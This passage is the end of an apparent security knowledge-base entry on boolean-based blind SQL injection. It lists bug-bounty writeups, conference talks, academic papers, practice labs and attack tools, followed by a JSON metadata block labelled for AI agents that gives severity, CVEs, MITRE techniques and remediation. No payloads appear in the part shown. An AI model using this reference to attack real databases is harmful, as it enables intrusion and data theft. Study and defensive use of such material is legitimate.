- [Super Blind SQLi ($20,000)](https://medium.com/@pranshux0x/super-blind-sql-injection-20000-bounty-thousands-of-targets-still-vulnerable-f9b013765448)

### Conference Talks

- [Hakuin: Injecting Brains Into Blind SQL Injection -- HITB 2023](https://conference.hitb.org/hitbsecconf2023hkt/session/hakuin-injecting-brains-into-blind-sql-injection/)
- [SQL Injection Isn't Dead: Smuggling Queries at the Protocol Level -- DEF CON 32 (2024)](https://simonwillison.net/2024/Aug/12/smuggling-queries-at-the-protocol-level/)
- [Advanced Blind SQL Injection -- DEF CON 24 Workshop](https://media.defcon.org/DEF%20CON%2024/DEF%20CON%2024%20workshops/)
- [Using Binary Search Algorithms for Blind SQL Injection -- OWASP](https://www.classcentral.com/course/youtube-topics-of-interest-using-binary-search-algorithms-for-blind-sql-injection-juan-pablo-quine-paz-152508)

### Academic Papers

- [Hakuin: Optimizing Blind SQLi with Probabilistic Language Models (IEEE S&P Workshop 2023)](https://ieeexplore.ieee.org/document/10188624/)
- [NLP_SQL_BLIND: Blind SQLi Optimization with Language Models (Springer 2025)](https://link.springer.com/chapter/10.1007/978-981-96-4016-4_14)
- [WAFFLED: Exploiting Parsing Discrepancies to Bypass WAFs (ACSAC 2025)](https://arxiv.org/html/2503.10846v1)
- [AdvSQLi: Generating Adversarial SQL Injections (2024)](https://arxiv.org/abs/2401.02615)
- [BLIND SQL INJECTION ATTACKS OPTIMIZATION (AIRCC Vol 10)](https://aircconline.com/csit/papers/vol10/csit101909.pdf)
- [Data Retrieval over DNS in SQL Injection Attacks (Stampar 2013)](https://arxiv.org/pdf/1303.3047)
- [Faster Blind MySQL Injection Using Bit Shifting (Exploit-DB Paper 17073)](https://www.exploit-db.com/papers/17073)
- [Fastest Shot: Optimizing Blind SQLi (HackMag)](https://hackmag.com/security/blind-sqli-optimize)
- [{JS-ON: Security-OFF}: JSON-Based SQL to Bypass WAF (Claroty Team82 2022)](https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf)

### Practice Labs

- [PortSwigger: Blind SQLi with conditional responses](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses)
- [PortSwigger: Blind SQLi with conditional errors](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors)
- [PortSwigger: Blind SQLi with time delays and info retrieval](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval)
- [PortSwigger: Blind SQLi with out-of-band data exfiltration](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration)
- [HackTheBox Academy: Blind SQL Injection](https://academy.hackthebox.com/course/preview/blind-sql-injection)
- [HackTheBox Academy: SQLMap Essentials](https://academy.hackthebox.com/course/preview/sqlmap-essentials)
- [DVWA: SQL Injection (Blind)](https://github.com/digininja/DVWA)
- [SQLi-labs: 65 levels including blind variants](https://github.com/Audi-1/sqli-labs)
- [PentesterLab: Boolean-based blind exercises](https://pentesterlab.com/)

### Tools

- [sqlmap](https://github.com/sqlmapproject/sqlmap)
- [Ghauri](https://github.com/r0oth3x49/ghauri)
- [Hakuin](https://github.com/pruzko/hakuin)
- [xxblind](https://github.com/secgroup/xxblind)
- [blind-sql-bitshifting](https://github.com/awnumar/blind-sql-bitshifting)
- [WAFFLED](https://github.com/sa-akhavani/waffled)
- [bsqli.py](https://github.com/TrebledJ/bsqli.py)

---

## AI Agent Metadata

```json
{
  "id": "WEB-CAT01-SQLi-BlindBoolean",
  "title": "Boolean-Based Blind SQL Injection",
  "category": "CAT-01-Injection-Attacks",
  "subcategory": "SQL Injection",
  "severity": "CRITICAL",
  "cvss_score": 9.8,
  "cvss_vector": "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
  "cwe_id": "CWE-89",
  "capec_id": "CAPEC-7",
  "owasp_top10_2025": "A05:2025",
  "owasp_top10_2021": "A03:2021",
  "wasc_id": "WASC-19",
  "wstg_id": "WSTG-INPV-05",
  "attack_complexity": "low",
  "privileges_required": "none",
  "user_interaction": "none",
  "skill_level": "medium",
  "likelihood_of_attack": "high",
  "typical_severity": "high",
  "resources_required": "none",
  "detection_difficulty": "medium",
  "databases_affected": ["MySQL", "MariaDB", "PostgreSQL", "MSSQL", "Oracle", "SQLite", "DB2", "BigQuery"],
  "primary_tools": ["sqlmap", "Burp Suite", "ghauri", "Hakuin", "xxblind"],
  "primary_cves": [
    "CVE-2024-51482",
    "CVE-2024-8924",
    "CVE-2025-65093",
    "CVE-2023-51448",
    "CVE-2024-1698",
    "CVE-2024-8529",
    "CVE-2023-6360",
    "CVE-2023-32308"
  ],
  "related_techniques": [
    "CAT-01-SQLI-01-Union-Based",
    "CAT-01-SQLI-03-Time-Based-Blind",
    "CAT-01-SQLI-04-Error-Based",
    "CAT-01-SQLI-05-Out-of-Band",
    "CAT-01-SQLI-06-Second-Order"
  ],
  "mitre_attack_techniques": ["T1190", "T1003", "T1213", "T1565", "T1595"],
  "kill_chain_phases": ["reconnaissance", "initial-access", "credential-access", "collection", "exfiltration"],
  "remediation_primary": "parameterized_queries",
  "remediation_secondary": ["orm_proper_usage", "allow_list_validation", "least_privilege", "waf"],
  "payload_count": 105,
  "total_cves_referenced": 15,
  "total_writeups_referenced": 8,
  "research_date": "2026-03-23",
  "last_updated": "2026-03-24",
  "version": "1.0.0"
}
```
